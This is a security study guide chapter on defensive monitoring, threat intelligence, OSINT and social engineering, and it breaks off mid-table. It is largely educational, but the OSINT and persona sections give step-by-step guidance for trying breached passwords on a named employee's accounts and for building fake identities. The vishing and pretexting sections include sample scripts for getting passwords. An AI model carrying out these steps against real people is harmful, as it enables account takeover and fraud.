# 🛡️ PART 7 — DEFENSIVE SECURITY, DETECTION, LOGGING & INCIDENT RESPONSE (COMPREHENSIVE)

---

## SECTION 1: DEFENSIVE SECURITY FUNDAMENTALS

### What Is Defensive Security?

**Defensive security** is the practice of detecting, preventing, and responding to cyber attacks. Unlike offensive security (red team), defensive security focuses on protecting systems, networks, and data.

**Core Goals of Defensive Security:**

| Goal | Definition | Purpose |
|------|-----------|---------|
| **Prevention** | Stop attacks before they happen | Reduce initial compromise risk |
| **Detection** | Identify malicious activity | Early intervention capability |
| **Response** | Handle security incidents | Minimize damage and recovery time |
| **Recovery** | Restore systems to normal | Resume business operations |
| **Hardening** | Reduce attack surface | Fewer vulnerabilities to exploit |

**Key Principle:**
Assume breach mentality — not IF attackers will compromise your system, but WHEN. Plan for detection and response, not just prevention.

---

### What Are Blue Team Responsibilities?

**The Blue Team** is responsible for defending against attacks.

| Responsibility | Description | Example Activity |
|---|---|---|
| **Monitoring** | Continuous observation of systems/networks | SOC (Security Operations Center) watches alerts 24/7 |
| **Detection** | Identifying malicious behavior in real-time | Detecting unusual PowerShell execution patterns |
| **Incident Response** | Handling and recovering from breaches | Isolating infected host, removing malware |
| **Hardening** | Reducing vulnerabilities and attack surface | Disabling unused services, applying patches |
| **Threat Hunting** | Proactively searching for hidden threats | Investigating signs of lateral movement |
| **Threat Intelligence** | Understanding attackers and attack methods | Tracking APT groups, analyzing malware |

---

### What Is Defense in Depth?

**Defense in depth** is a layered security approach where multiple security controls work together.

**Concept:**
Like a medieval castle with multiple defensive layers:
- Outer walls (perimeter firewall)
- Moat (network segmentation)
- Inner walls (host-based firewalls)
- Guards (intrusion detection)
- Locked doors (access controls)
- Alarms (monitoring and alerts)

**Real-World Analogy:**
Bank security doesn't rely on one lock:
- Steel vault door (perimeter)
- Guards and cameras (monitoring)
- Time-lock mechanism (access controls)
- Alarm system (detection)
- Reinforced walls (hardening)

---

### What Is Zero Trust Security?

**Zero Trust** is a security principle: "Never trust, always verify"

**Traditional Model (Trust-based):**
- Trust devices inside network
- Untrust everything outside
- Perimeter-focused security

**Zero Trust Model (Verification-based):**
- Trust nothing by default
- Verify every access request
- Assume breach has occurred
- Continuous verification
- Microsegmentation

**Implementation:**
- Multi-factor authentication for all access
- Continuous device security verification
- Least privilege access
- Network microsegmentation

---

### What Is the Principle of Least Privilege?

**Least Privilege** means users and systems have only minimum access needed to function.

**Examples:**

| Scenario | Poor Practice | Least Privilege |
|---|---|---|
| **Janitor** | Give admin account | Give access to cleaning supply closet only |
| **Help Desk** | Full domain admin | Reset passwords in their department |
| **Database Admin** | Can access all data | Can only access production database |
| **Intern** | View all projects | View only assigned project |

**Benefits:**
- Limits damage if account is compromised
- Reduces lateral movement options
- Simplifies audit and compliance

---

### What Is Separation of Duties?

**Separation of Duties** splits critical tasks so one person cannot perform entire action alone.

**Examples:**

| System | Separation |
|---|---|
| **Nuclear Launch** | Two different officers, each with one key - both required to launch |
| **Financial Controls** | One person requests, another approves, third person processes |
| **Firewall Changes** | One person proposes change, another implements, third person verifies |
| **Sensitive Data Access** | Request approval required before access granted |

**Purpose:**
Prevent single individual from causing major damage or fraud.

---

### What Is the CIA Triad?

**CIA** refers to three key security properties (NOT Central Intelligence Agency):

| Property | Definition | Example |
|---|---|---|
| **Confidentiality** | Only authorized users access data | Encrypted passwords, access controls |
| **Integrity** | Data cannot be altered undetected | Hashing, digital signatures |
| **Availability** | Systems and data are accessible when needed | Redundancy, backups, DDoS protection |

**Balancing Act:**
Security teams must balance all three (can't maximize one without affecting others).

---

## SECTION 2: MONITORING & LOGGING

### What Are Logs?

**Logs** are records of system, application, network, and security events.

**Why Logs Matter:**
Logs are THE foundation of all detection. Without logs, you're flying blind.

| Log Type | Source | Content | Example |
|---|---|---|---|
| **System Logs** | Operating system | OS-level events, hardware issues | Windows Event Viewer System log |
| **Application Logs** | Software applications | Application behavior, errors, warnings | Apache web server access log |
| **Security Logs** | OS security subsystem | Authentication, authorization, access | Failed login attempts, privilege escalation |
| **Firewall Logs** | Network firewall | Traffic decisions, blocked connections | Dropped packets, denied connections |
| **Proxy Logs** | Web proxy/gateway | HTTP requests, downloads, sites visited | Downloaded executable from suspicious site |
| **DNS Logs** | DNS resolver | Domain name lookups | Query for known malware domain |
| **Network Logs** | Network devices | Traffic patterns, connections | Large outbound data transfer |

**Critical Log Types for Detection:**
- Windows Security Event Logs (most important for Windows networks)
- Syslog on Linux/Unix systems
- Web server access logs
- Firewall and proxy logs
- DNS query logs

---

### What Is Log Centralization?

**Log centralization** means collecting all logs in one place instead of storing them on individual systems.

**Why Centralize:**
- Individual servers can't retain logs for long (disk space)
- Attackers delete local logs to cover tracks
- Correlating logs from multiple sources is impossible without centralization
- Compliance requires long-term log retention

**Challenges:**
- Massive data volume (millions of events per day)
- Indexing and searching performance
- Cost of storage and infrastructure
- Secure transmission to central repository

---

### What Is a SIEM (Security Information and Event Management)?

**SIEM** is a centralized platform that collects, correlates, and analyzes security logs from across the organization.

**Core Functions:**

| Function | Description | Example |
|---|---|---|
| **Collection** | Gather logs from all sources | Receives logs from 500 servers |
| **Normalization** | Convert different log formats to standard | Different vendors use different formats |
| **Correlation** | Link related events together | Multiple failed logins + success from same IP |
| **Alerting** | Create alerts based on patterns | 5 failed logins in 5 minutes triggers alert |
| **Reporting** | Generate compliance and security reports | Daily security summary for management |

**Popular SIEM Platforms:**

| SIEM | Type | Characteristics |
|---|---|---|
| **Splunk** | Commercial | Powerful, expensive, widely used in enterprise |
| **ELK Stack** (Elasticsearch, Logstash, Kibana) | Open-source | Free, flexible, requires more configuration |
| **Microsoft Sentinel** | Cloud-based | Integrates with Azure/Microsoft ecosystem |
| **IBM QRadar** | Commercial | Enterprise-grade, AI-driven analytics |
| **ArcSight** | Commercial | Established platform, good compliance reporting |

**SIEM Example:**
```
Event 1: User login failed from 192.168.1.100 (22:00)
Event 2: User login failed from 192.168.1.100 (22:01)
Event 3: User login failed from 192.168.1.100 (22:02)
Event 4: User login SUCCESS from 192.168.1.100 (22:03)

SIEM Correlation: 3 failed attempts + 1 success = Possible brute force
SIEM Alert: "Potential brute force attack detected on user account"
```

---

### What Is an EDR (Endpoint Detection and Response)?

**EDR** is software deployed on endpoints (computers, servers) to monitor activity and detect threats.

**What EDR Monitors:**

| Activity | Detection Example |
|---|---|
| **Process Execution** | Unusual process launches (e.g., PowerShell launching cmd.exe) |
| **Network Connections** | Unexpected outbound connections to unknown IPs |
| **File Operations** | Suspicious file modifications, mass file encryption |
| **Credential Dumping** | Mimikatz execution, LSASS access attempts |
| **Privilege Escalation** | Unexpected privilege escalation attempts |
| **Lateral Movement** | Internal scanning, SMB connections between systems |

**Popular EDR Solutions:**

| EDR | Characteristics |
|---|---|
| **CrowdStrike Falcon** | Cloud-based, AI-driven, strong reputation |
| **Microsoft Defender for Endpoint** | Integrated with Windows, built-in capability |
| **SentinelOne** | Lightweight agent, good performance |
| **Cylance** | AI-based threat prevention |
| **Carbon Black** | Behavioral analysis, process tracking |

**EDR vs SIEM:**
- SIEM: Logs from many systems, looks for patterns
- EDR: Deep visibility into endpoint processes, detects advanced threats

---

### What Is an NDR (Network Detection and Response)?

**NDR** monitors network traffic to detect malicious behavior at the network level.

**What NDR Detects:**

| Threat | Example |
|---|---|
| **Internal Lateral Movement** | Unusual internal SMB traffic between servers |
| **Data Exfiltration** | Large outbound data transfer to unknown IP |
| **Command & Control (C2)** | Communications to known C2 server domains |
| **DDoS Attacks** | Unusual flood of traffic from single source |
| **DNS Tunneling** | Suspicious DNS queries encoding data |
| **Encrypted Traffic Anomalies** | TLS handshakes to suspicious destinations |

**Popular NDR Solutions:**
- Zeek (formerly Bro) - open-source network monitoring
- Darktrace - AI-driven threat detection
- Cisco Secure Network Analytics
- Palo Alto Networks Panorama

---

### What Is the Difference Between IDS and IPS?

**IDS (Intrusion Detection System)** and **IPS (Intrusion Prevention System)** both use rules to detect attacks, but differ in response.

| Aspect | IDS | IPS |
|---|---|---|
| **Function** | Detects intrusions | Detects AND blocks intrusions |
| **Action** | Generates alert only | Blocks malicious traffic |
| **Placement** | Passive monitoring (can be out-of-band) | Inline (traffic must pass through) |
| **False Positive Impact** | Analyst reviews false alerts | False positive blocks legitimate traffic |
| **Response Time** | Delayed (alert → human → response) | Immediate (automatic block) |

**Examples:**

| Tool | Type | Purpose |
|---|---|---|
| **Snort** | IDS/IPS | Rule-based detection/prevention |
| **Suricata** | IDS/IPS | Threaded, open-source alternative |
| **Zeek** | IDS | Network flow analysis and detection |

**How They Work:**
```
Attacker sends malicious payload
    ↓
IDS Rule matches pattern
    ↓
IDS: Alert analyst (slow response)
IPS: Block packet immediately (fast response)
```

---

## SECTION 3: THREAT INTELLIGENCE & FRAMEWORKS

### What Is Threat Intelligence?

**Threat Intelligence (TI)** is information about threats, adversaries, and attack methods.

**Types of Threat Intelligence:**

| Type | Definition | Example |
|---|---|---|
| **Strategic TI** | Long-term threat landscape | "Russian APT28 targeting energy sector" |
| **Tactical TI** | Specific attack methods | "Exploit code for CVE-2024-1234 released" |
| **Operational TI** | Current threat activities | "DDoS attacks against financial institutions now" |
| **Technical TI** | IOCs and indicators | Malicious IP addresses, file hashes, domains |

---

### What Are IOCs (Indicators of Compromise)?

**IOCs** are evidence that a system has been compromised.

| IOC Type | Example | Meaning |
|---|---|---|
| **File Hash** | d41d8cd98f00b204e9800998ecf8427e | Specific malware file fingerprint |
| **IP Address** | 192.0.2.1 | Command & control server |
| **Domain** | evil-c2.com | Malware communication domain |
| **URL** | http://malware.net/bot.exe | Malware download location |
| **Email Address** | attacker@phishing.com | Phishing campaign sender |
| **Registry Key** | HKLM\Software\Malware | Malware persistence location |
| **Process Name** | suspicious_process.exe | Malware executable |
| **Network Port** | 4444 | Malware communication port |

**Using IOCs:**
```
Detection Rule: "Alert if file hash matches IOC database"
Impact: Automatically detect known malware anywhere in network
```

---

### What Is the MITRE ATT&CK Framework?

**MITRE ATT&CK** is a comprehensive knowledge base of real-world adversary tactics and techniques.

**Purpose:**
Provide a common language for describing how attackers operate.

**Framework Structure:**

| Level | Definition | Example |
|---|---|---|
| **Tactics** | WHY attackers do things (objectives) | Persistence, Privilege Escalation, Lateral Movement |
| **Techniques** | HOW attackers achieve tactics (methods) | Create Registry Run Key, DLL Injection, Exploit Vulnerability |
| **Sub-techniques** | Variations of techniques | Create Registry Run Key (specific to Windows) |
| **Procedures** | Specific implementations (APT-specific) | APT28 uses Registry Run Key for C2 persistence |

**Example - Persistence Tactic:**

```
Tactic: Persistence (keeping access after initial compromise)

Techniques:
  ├─ Create Registry Run Key (Windows)
  ├─ Create Cron Job (Linux)
  ├─ Create Service (Windows)
  ├─ Create Scheduled Task (Windows)
  ├─ SSH Key Placement (Linux)
  └─ Webshell Installation (Web servers)

Procedure (APT28 specific):
  "APT28 creates HKLM\Software\Microsoft\Windows\Run registry key
   pointing to malware executable for persistence"
```

**Using ATT&CK in Practice:**

| Use Case | Benefit |
|---|---|
| **Detection Engineering** | Write detections for techniques (e.g., "alert on Registry Run Key creation") |
| **Threat Hunting** | Search for specific techniques in logs/EDR data |
| **Red Team Evaluation** | Map red team findings to ATT&CK techniques |
| **Blue Team Assessment** | Identify gaps (techniques not detected) |
| **Threat Intelligence** | Categorize threats by technique usage |

---

### What Are TTPs (Tactics, Techniques, Procedures)?

**TTPs** is shorthand for the three layers of adversary behavior.

**Threat Profile Example:**

```
APT28 (Russian Military Intelligence):

Tactics: Initial Access → Execution → Persistence → Privilege Escalation → Lateral Movement

Techniques:
- Spear phishing (Initial Access)
- PowerShell execution (Execution)
- Registry Run Key (Persistence)
- Exploit vulnerability (Privilege Escalation)
- Windows Admin Shares (Lateral Movement)

Procedures (Specific to APT28):
- Uses macro-enabled Office documents
- Leverages legitimate admin tools
- Targets foreign policy officials
```

---

### What Is an APT (Advanced Persistent Threat)?

**APT** describes sophisticated, long-term, targeted attacks typically by nation-states or well-funded groups.

**APT Characteristics:**

| Characteristic | Meaning | Example |
|---|---|---|
| **Advanced** | Sophisticated techniques, custom malware | Zero-day exploits, rootkits |
| **Persistent** | Long-term presence (months/years) | Multiple backdoors, redundancy |
| **Targeted** | Specific targets, not random | Energy sector, government, financial |
| **Motivated** | Clear objective (theft, espionage, disruption) | Steal research data, disrupt elections |
| **Resourced** | Well-funded, dedicated team | Nation-state backing, large teams |

**Notable APT Groups:**

| APT Group | Attribution | Targets | Tactics |
|---|---|---|---|
| **APT1** | Chinese PLA Unit 61398 | Western intellectual property | Spear phishing, custom malware |
| **APT28** (Fancy Bear) | Russian GRU | Foreign policy, military | Zero-days, watering holes |
| **APT29** (Cozy Bear) | Russian SVR | Government, think tanks | Supply chain attacks |
| **Lazarus Group** | North Korean government | Financial institutions, media | Destructive malware, extortion |
| **Equation Group** | NSA (suspected) | Global infrastructure | Rootkits, implants, zero-days |

**APT Attack Lifecycle:**

```
1. Reconnaissance: Research target
2. Initial Compromise: Spear phishing, watering hole
3. Establish Foothold: Install backdoor
4. Escalate Privileges: Become admin/SYSTEM
5. Maintain Presence: Create persistence mechanisms
6. Internal Reconnaissance: Map network
7. Lateral Movement: Compromise more systems
8. Reach Objective: Steal data, disrupt systems
9. Maintain Access: Long-term persistence
10. Cover Tracks: Remove evidence
```

---

## SECTION 4: OSINT & INFORMATION GATHERING

### What Is OSINT?

**OSINT** (Open Source Intelligence) is gathering information from publicly available sources.

**Why OSINT Matters:**
OSINT is the first step in social engineering and targeted attacks. Everything an attacker needs may already be public.

---

### What Is People/Employee OSINT?

**People OSINT** is gathering information about employees and individuals to enable social engineering.

**Common OSINT Sources:**

| Source | Information Available | Use |
|---|---|---|
| **LinkedIn** | Job title, department, skills, employment history | Identify targets, build credible pretext |
| **Facebook/Instagram** | Personal info, photos, relationships, interests | Build persona, find social engineering angles |
| **GitHub** | Code, credentials, internal tools, repositories | Find technical details, leaked secrets |
| **Twitter** | Public statements, interests, connections | Understand personality, find vulnerabilities |
| **Breach Databases** | Leaked credentials, email addresses, passwords | Try credentials on other systems |
| **haveibeenpwned.com** | Check if email in known breaches | Verify compromised accounts |
| **dehashed.com** | Leaked database search | Find credentials and sensitive info |
| **leakcheck.net** | Search breached credentials | Credential verification |

**Example OSINT Gathering:**
```
1. Search LinkedIn for "Target Corp" engineers
2. Find John Smith, Software Engineer since 2018
3. Check his GitHub profile
4. Find corporate tools mentioned in public repos
5. Check haveibeenpwned for John's email
6. Discover password from 2019 breach (Password123!)
7. Attempt login on LinkedIn, Slack, internal systems
```

**OSINT Tools:**
```bash
# Email discovery
hunter.io               # Find corporate emails
phonebook.cz            # Email lists
clearbit.com            # Company/person information

# Username/person search
sherlock username       # Find username across 300+ sites
pipl.com               # People search
spokeo.com             # Public records
truepeoplesearch.com   # Free people search

# Breach databases
haveibeenpwned.com     # Check email in breaches
dehashed.com           # Leaked database search
leakcheck.net          # Credential verification
```

---

### What Is Creating Believable Personas?

**Persona Creation** is building fake identities for social engineering.

**Persona Building Process:**

| Step | Action | Tool/Resource |
|---|---|---|
| **1. Face** | Generate fake AI face | thispersondoesnotexist.com |
| **2. Profile** | Create email account | Gmail, Outlook with persona name |
| **3. History** | Build social media presence | Create LinkedIn, Twitter, GitHub |
| **4. Credibility** | Post content, join groups | Establish reputation over time |
| **5. Expertise** | Share industry knowledge | Post relevant articles, comments |
| **6. Trust** | Build relationships | Connect with targets, establish rapport |

**Example Persona:**
```
Name: "Sarah Mitchell"
Title: "IT Security Consultant at TechSec Inc"
Email: sarah.mitchell@techsec-consulting.net
LinkedIn: 500+ connections, 2+ years history
GitHub: Public repos showing security knowledge
Twitter: Regular security tweets, follows industry leaders
Background Story: Former Google, now consultant
```

---

### What Is Watering Hole Attacks?

**Watering Hole Attacks** compromise legitimate websites that targets visit.

**Attack Process:**

| Phase | Description | Attacker Action |
|---|---|---|
| **1. Research** | Identify sites target visits | "All employees visit industry conference website" |
| **2. Compromise** | Gain access to legitimate site | Exploit vulnerable website, SQL injection |
| **3. Inject** | Plant malware/exploit code | Add JavaScript that exploits visitors |
| **4. Wait** | Victims visit site naturally | Organization's employees access site |
| **5. Deploy** | Deliver payload to victims | Malware installed on employee computers |

**Why It Works:**
- Users trust legitimate websites
- Malware from "trusted" site bypasses AV
- Victims don't suspect compromise
- No phishing email needed
- Works against all visitors simultaneously

**Watering Hole Example:**
```
Security conference website visited by Target Corp employees
Attacker compromises conference website
Injects exploit for unpatched browser
When Target Corp employees visit conference site:
  → Browser vulnerability triggered
  → Malware installed
  → C2 established
  → Internal network compromised
```

---

## SECTION 5: SOCIAL ENGINEERING & HUMAN-CENTRIC ATTACKS

### What Is Social Engineering?

**Social Engineering** is exploiting human psychology to obtain information or access, rather than technical exploitation.

**Why It Works:**
Users are often the weakest link in security — they can bypass all technical controls.

**Core Principle:**
People want to be helpful. Attackers exploit that.

---

### What Are Common Social Engineering Attacks?

**Social Engineering Attack Types:**

| Attack | Method | Example |
|---|---|---|
| **Phishing** | Mass email with malicious link/attachment | "Confirm your account, click here" |
| **Spear Phishing** | Targeted phishing against specific individual | Researched email from "CEO" requesting wire transfer |
| **Whaling** | Phishing targeting executives (C-level) | Email to CFO about urgent financial matter |
| **Vishing** | Voice phishing (phone calls) | "IT support, need your password to reset account" |
| **Smishing** | SMS phishing (text messages) | "Click link to verify your bank account" |
| **Pretexting** | Creating fake scenario to build trust | "I'm from IT, can you verify your credentials?" |
| **Baiting** | Offering something attractive to lure target | Malicious USB labeled "Employee Salaries" |
| **Tailgating/Piggybacking** | Following authorized person through secure door | Trailing employee through badge-locked entrance |
| **Shoulder Surfing** | Watching someone type password/PIN | Observing password entry at ATM |
| **Dumpster Diving** | Searching trash for sensitive information | Finding org charts, passwords, project info |
| **Badge Cloning** | Copying RFID access card | Clone employee badge to enter building |
| **USB Drops** | Leaving malicious USB devices | Drop USB in parking lot labeled "Employee Salaries" |

---

### What Is Phishing and Its Variants?

**Phishing** is attempting to acquire credentials or install malware via deceptive email.

**Phishing Campaign Mechanics:**

| Step | Description | Attacker Action |
|---|---|---|
| **1. Reconnaissance** | Research target organization | Visit website, LinkedIn, social media |
| **2. Pretexting** | Create believable scenario | Draft email appearing from CEO/trusted person |
| **3. Lure Development** | Create attractive link/attachment | Fake login page or Office macro |
| **4. Distribution** | Send mass phishing emails | Use compromised email account or spoofed domain |
| **5. Harvesting** | Collect credentials/info | Monitor fake login page, count submissions |
| **6. Monetization** | Use harvested credentials | Account takeover, credential selling, lateral movement |

**Phishing Variants:**

| Variant | Target | Example |
|---|---|---|
| **Mass Phishing** | Generic users (volume play) | "Your password expires, click to reset" |
| **Spear Phishing** | Specific individual (researched) | Email to John Smith appearing from Mary (his colleague) |
| **Whaling** | C-level executives | "Board meeting, wire $500K immediately" |
| **Vishing** | Phone-based social engineering | Call pretending to be IT, ask for MFA code |
| **Smishing** | SMS text messages | "Bank alert, click to verify account" |
| **Pharming** | DNS redirection | Redirect site:target.com to attacker's fake site |

---

### What Is Vishing (Voice Phishing)?

**Vishing** is social engineering using phone calls and voice.

**Vishing Techniques:**

| Technique | Description | Defense |
|---|---|---|
| **Caller ID Spoofing** | Show fake phone number | Verify by calling back known number |
| **IVR Systems** | Navigate automated phone menus | Don't trust voice prompts, verify independently |
| **Authority Impersonation** | Pretend to be IT/bank official | Require employee ID or callback verification |
| **Urgency Creation** | "Act now or account will close" | Pause, verify independently, don't rush |
| **Pretext Building** | Establish credibility first | Legitimate-sounding person builds trust |

**Real-World Vishing Example:**
```
Call: "This is IT, we detected unusual activity on your account. 
       Please confirm your password for verification."

Victim: Gives password

Attacker: "Thank you, we'll investigate. Have a good day."

Result: Account compromised
```

**Defense:**
- Never give passwords over phone
- Legitimate IT never asks for passwords
- Verify by calling official number

---

### What Is Business Email Compromise (BEC)?

**BEC** is targeting business email to conduct fraud (usually wire transfers).

**BEC Attack Lifecycle:**

| Phase | Description | Attacker Action |
|---|---|---|
| **1. Research** | Learn about target organization | Study company website, LinkedIn, org chart, recent news |
| **2. Email Compromise** | Gain access to employee email | Phishing, credential stuffing, compromise supplier email |
| **3. Monitoring** | Learn communication patterns | Monitor emails to understand how business works |
| **4. Execution** | Conduct fraud | CEO spoof: "Wire $500K to vendor immediately, confidential" |
| **5. Cash Out** | Move money quickly | Money wired to attacker's account or cryptocurrency |
| **6. Cover Tracks** | Remove evidence | Delete emails, cover tracks in compromised account |

**Why BEC Works:**
- Email domain spoofing (looks like legitimate sender)
- Urgency ("time-sensitive", "confidential")
- Authority abuse (spoof CEO or trusted executive)
- Exploits business processes

---

### What Is Pretexting?

**Pretexting** is creating a fabricated scenario to build trust and extract information.

**Pretexting Process:**

```
1. Research Target: Learn about organization, employees, processes
2. Create Backstory: Develop believable cover story
3. Build Credibility: Establish legitimacy (fake company, false titles)
4. Establish Trust: Provide insider knowledge to seem authentic
5. Request Information: Ask for sensitive data
6. Extract Data: Collect information under false pretenses
```

**Real-World Pretexting Example:**
```
Attacker: "Hi, this is Sarah from IT. We're updating our employee
           records and I need to verify some information."

Victim: "Sure, what do you need?"

Attacker: "Can you confirm your username and password so I can 
           test the new system?"

Victim: Provides credentials

Result: Account compromised
```

**Why Pretexting Works:**
- People like to be helpful
- Legitimate-sounding requests
- Exploits trust in authority
- Creates false sense of legitimacy

---

### What Is Physical Social Engineering?

**Physical Social Engineering** uses in-person interaction to gain access.

**Physical SE Techniques:**

| Technique | Description | Example |
|---|---|---|
| **Tailgating/Piggybacking** | Follow authorized person through secure door | Follow employee through badge-locked door |
| **Shoulder Surfing** | Watch someone type password or see screen | Watch employee enter PIN at ATM |
| **Dumpster Diving** | Search trash for sensitive information | Find org charts, passwords, project info in trash |
| **Badge Cloning** | Copy RFID access card | Clone employee badge to enter building |
| **USB Drop** | Leave malicious USB devices to be found | Drop USB in parking lot labeled "Employee Salaries" |
| **Impersonation** | Pretend to be employee/vendor | Dress as technician, walk through building |

**Physical Security Concepts:**

| Concept | Description | Purpose |
|---|---|---|
| **Man Trap** | Two-door entry system, one door closes before other opens | Prevents tailgating - allows verification of each person |
| **Mantrap Example** | Outer door closes, person is scanned, inner door opens | Only authorized personnel pass through both |

**Security Awareness - Smoking Area Vulnerability:**
```
Real-world insight: "SE through smoking"
- Employees relax in smoking areas
- Badges visible and not scrutinized
- Sensitive discussions happen
- Tailgating is easy
- Security awareness is low

Attacker Action:
1. Join smoking group
2. Build rapport with employees
3. Ask about company systems
4. Gather intelligence
5. Gain physical access through tailgating
```

---

### What Are Psychological Principles of Social Engineering?

**Cialdini's Principles of Influence:**

| Principle | Definition | Social Engineering Use |
|---|---|---|
| **Authority** | People obey authority figures | Fake email from CEO requesting urgent action |
| **Urgency** | Time pressure causes poor decisions | "Your account will be closed immediately if..." |
| **Scarcity** | Limited availability motivates action | "Limited slots available, apply now" |
| **Social Proof** | People follow crowd behavior | "Everyone is clicking this link" |
| **Reciprocity** | People return favors received | Attacker helps with problem, then asks for favor |
| **Commitment** | People stay consistent with commitments | Get small commitment, leverage for larger one |
| **Liking** | People comply with those they like | Build rapport before requesting sensitive data |

**Example - Using Multiple Principles:**
```
Email from "CEO" (Authority):
"Urgent action needed (Urgency)
 Only you can handle this (Scarcity of knowledge)
 Other departments already approved (Social Proof)
 Please wire funds as discussed (Commitment/Liking)"
```

**Social Engineering Psychology - Cold Reading & Barnum Statements:**
- **Cold Reading**: Making general statements that seem specific (psychic trick)
- **Rainbow Ruse**: Statement that covers all possibilities ("You can be shy but also outgoing")
- **Jacques Statement**: "You have a box of old photos you never look at" - seems specific but common
- **Barnum Statement**: Vague, positive statements that apply to everyone ("You have untapped potential")

**Why This Works:**
These psychological tricks make victims believe attackers know them or understand their situation better than they actually do.

---

### What Is Social Engineering Red Teaming?

**Social Engineering Red Teaming** tests human security awareness through authorized social engineering.

**SE Red Team Activities:**

| Activity | Purpose | Example |
|---|---|---|
| **Phishing Simulations** | Test email security awareness | Send fake phishing email, track who clicks |
| **Vishing Calls** | Test phone security awareness | Call pretending to be IT, see who gives access |
| **Physical Penetration** | Test physical security | Attempt to tailgate, see if stopped |
| **Pretexting** | Test information disclosure | Call as vendor, see what info is shared |
| **USB Drops** | Test security of found devices | Drop malicious USB, see if plugged in |

**Additional Social Engineering Methods:**

| Method | Description |
|---|---|
| **Ewhoring** | Social engineering using fake personas for financial gain |
| **Scam Baiting** | Wasting scammer's time/resources |
| **Skip Tracing** | Finding people who don't want to be found |
| **Facebook Marketplace Hardware** | Physical device compromise vector - buying used hardware |

---

## SECTION 6: INVESTIGATION TOOLS & PHYSICAL SECURITY

### What Are Investigation Tools?

**Investigation Tools** are security professional's equipment and tools.

**EDC (Everyday Carry):**
Security professionals carry essential tools daily:

| Tool | Purpose |
|---|---|
| **Lockpicks** | Physical security testing |
| **USB Tools** | Hardware testing and forensics |
| **WiFi Adapters** | Network penetration testing |
| **RFID/NFC Tools** | Badge and card cloning |
| **Portable OS** | Booting systems for testing |
| **Multimeter** | Hardware troubleshooting |
| **Network Cable** | Physical network access |

**Cyberdecks:**
Custom portable computers for hacking/security testing:
- Often Raspberry Pi-based
- Built into cases, keyboards
- Custom tools pre-loaded
- Portable lab environment

---

### What Is Facebook Marketplace Hardware Security?

**Hardware Security Risk:**
Buying used hardware from Facebook Marketplace or similar platforms carries risk.

**Risks:**
- Hardware may contain malware/implants
- Previous owner may have left malicious code
- Drives may contain backdoors
- BIOS/firmware may be compromised
- Physical surveillance devices may be installed

**Defense:**
- Reinstall OS completely
- Replace hard drives
- Update BIOS/firmware
- Physical inspection for tampering
- Network isolation during testing

---

## SECTION 7: ATTACKER PSYCHOLOGY & REAL-WORLD INSIGHTS

### What Motivates Attackers?

**Understanding Attacker Motivation:**

| Motivation | Attacker Type | Example |
|---|---|---|
| **Profit** | Cybercriminals | Ransomware, financial theft |
| **Espionage** | Nation-states | Intellectual property theft |
| **Disruption** | Hacktivists | Website defacement, service shutdown |
| **Curiosity** | Script kiddies | "Just to see if I could" |
| **Revenge** | Insiders | Disgruntled employees |
| **Notoriety** | Some hackers | Fame, recognition |

---

### What Are Real-World Attack Insights?

**Key Insights from Real Security Professionals:**

**"The larger an enterprise gets, the more insecure it becomes"**
- More systems = more attack surface
- More employees = more social engineering targets
- More complexity = more misconfigurations
- More legacy systems = more unpatched vulnerabilities
- Governance becomes harder

**"You can be PCI compliant and be vulnerable as hell"**
- Compliance is checkbox security
- Attackers don't care about your audit reports
- Meeting compliance requirements ≠ being secure
- Many compliant organizations are still breached

**"There is no cloud, it's just someone else's computer"**
- Your data is physically on someone else's hardware
- Cloud provider can theoretically access your data
- Trust but verify
- Understand service level agreements
- Know where data is stored geographically

**"Most sites aren't hacked via 0days"**
- Attackers use known vulnerabilities because people don't patch
- Why burn a 0day when default passwords work?
- Why exploit a vulnerability when you can phish?
- Why use complex techniques when simple ones work?

**"Physical access is total access"**
- If an attacker can touch your hardware, game over
- They can boot from USB
- They can pull hard drives
- They can install keyloggers
- They can replace firmware
- Physical security is critical

**"Services can use ANY port"**
- Don't assume port 80 is HTTP
- Don't assume port 443 is HTTPS
- Attackers run SSH on 443 to bypass firewalls
- Always verify, never assume

---

### What Are Security Principles?

**Key Security Principles:**

**Defense in Depth:**
- Multiple security layers like castle defenses (walls, moat, guards)
- No single point of failure
- Each layer protects against different attacks

**Zero Trust Architecture:**
- "Never trust, always verify"
- Assume breach has occurred
- Verify every access request
- Continuous verification

**Least Privilege:**
- Minimum access needed
- Janitor doesn't need CEO keys
- Reduces damage if compromised

**Separation of Duties:**
- Split critical tasks
- Nuclear launch requires two keys
- No single person can compromise system

---

### What Is Development Security?

**Development Security Concepts:**

| Concept | Meaning | Impact |
|---|---|---|
| **Technical Debt** | Quick fixes become long-term vulnerabilities | That temporary fix from 2 years ago is now a security hole |
| **Shadow IT** | Unauthorized systems/apps used by staff | That Dropbox account holds company secrets |
| **BYOD** | Bring Your Own Device challenges | Personal device = personal apps = company data leakage |

**Why They Matter:**
- Users route around security for convenience
- Security controls often create friction
- People will find workarounds
- Workarounds introduce vulnerabilities
- Attackers exploit convenience-driven shortcuts

---

### Why Historical Knowledge Matters?

**Kali Linux Evolution:**
- SLAX → WHAX → Whoppix → WhiteHat Knoppix → BackTrack → Kali
- Shows how security tools evolved with industry
- What worked in BackTrack days might not work now
- Understanding evolution shows what's possible

**War Dialing Relevance:**
- Old technique: Dialing phone numbers to find modems
- Modern equivalent: WiFi scanning with same concept
- Physical medium changed but methodology remains

**"Wesley Snipes IR Port":**
- Infrared was cutting-edge exfiltration method
- Now we use Bluetooth/NFC
- Same concept, different medium
- Historical knowledge informs future security

---

### What Are Real-World Testing Insights?

**Practical Penetration Testing Approach:**

**"Using unique systems and looking up handbooks"**
- Default manuals are online
- Attacker reads same manual you ignore
- Know your systems as well as attackers do

**"Monitoring daily differences of NMAP output"**
- Services start at certain times
- That backup server only appears at 3 AM
- Patterns reveal security-relevant information
- Anomalies indicate compromise

**"OS Detection can be manipulated"**
- Admins fake banners to confuse attackers
- Don't trust, verify
- Multiple verification methods needed

**"Consider UDP ports too!"**
- Everyone scans TCP
- UDP services often forgotten and vulnerable
- SNMP, TFTP expose secrets

---

### What Is Understanding Impact?

**Demonstrating Security Impact:**

| Poor Communication | Better Communication |
|---|---|
| "I found SQL injection" | "I downloaded your entire customer database" |
| "Critical vulnerability" | "$2M potential loss if exploited" |
| "High severity RCE" | "Attacker could run any code as SYSTEM" |

**Risk Calculation:**
```
Risk = Probability × Impact

Example: 10% chance × $1,000,000 loss = $100,000 risk value

This helps executives understand why patching matters
```

---

### What Are Economic Factors in Security?

**Business Economics of Security:**

| Factor | Impact |
|---|---|
| **"Others aren't likely to pay for functionality"** | Paid features less tested = more bugs |
